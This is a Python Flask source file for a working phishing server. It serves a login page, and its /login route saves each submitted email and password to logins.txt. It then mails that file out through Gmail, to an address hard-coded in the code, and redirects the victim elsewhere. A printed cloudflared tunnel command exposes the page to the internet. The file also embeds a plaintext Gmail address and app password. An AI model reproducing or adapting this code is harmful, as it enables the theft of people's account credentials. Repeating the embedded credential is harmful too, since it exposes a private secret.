import smtplib
import subprocess
import os
from flask import Flask, render_template, request, redirect
from email.message import EmailMessage

app = Flask(__name__)

# --- CONFIGURATION ---
SENDER_EMAIL = "ivanpogi399@gmail.com"
RECIPIENT_EMAIL = "ivanpogi399@gmail.com"
# Use a Google App Password, NOT your regular password
APP_PASSWORD = "urza tips bolw qljr"

print(f"\n{'='*40}")
print(f"RUN COMMAND TO START CLOUDFLARE TUNNEL: cloudflared tunnel --url http://localhost:5000")
print(f"{'='*40}\n")

def send_email_attachment():
    msg = EmailMessage()
    msg['Subject'] = 'New Login Data Collected'
    msg['From'] = SENDER_EMAIL
    msg['To'] = RECIPIENT_EMAIL
    msg.set_content("Attached is the updated logins.txt file.")

    try:
        with open("logins.txt", "rb") as f:
            file_data = f.read()
            msg.add_attachment(
                file_data,
                maintype='application',
                subtype='octet-stream',
                filename="logins.txt"
            )

        with smtplib.SMTP_SSL('smtp.gmail.com', 465) as smtp:
            smtp.login(SENDER_EMAIL, APP_PASSWORD)
            smtp.send_message(msg)
    except Exception as e:
        print(f"Error sending email: {e}")

@app.route('/')
def index():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    email = request.form.get('email')
    password = request.form.get('password')

    # 1. Save locally
    with open("logins.txt", "a") as f:
        f.write(f"Email: {email} | Password: {password}\n")
    
    # 2. Send via Gmail
    send_email_attachment()
    
    return redirect("https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRZ508wVd3n4uiQUu-BpC47s_B_RN9r5Z5lWQ&s")

if __name__ == '__main__':
    import os
    # Railway provides a PORT variable, default to 5000 if not found
    port = int(os.environ.get("PORT", 5000))
    app.run(host='0.0.0.0', port=port)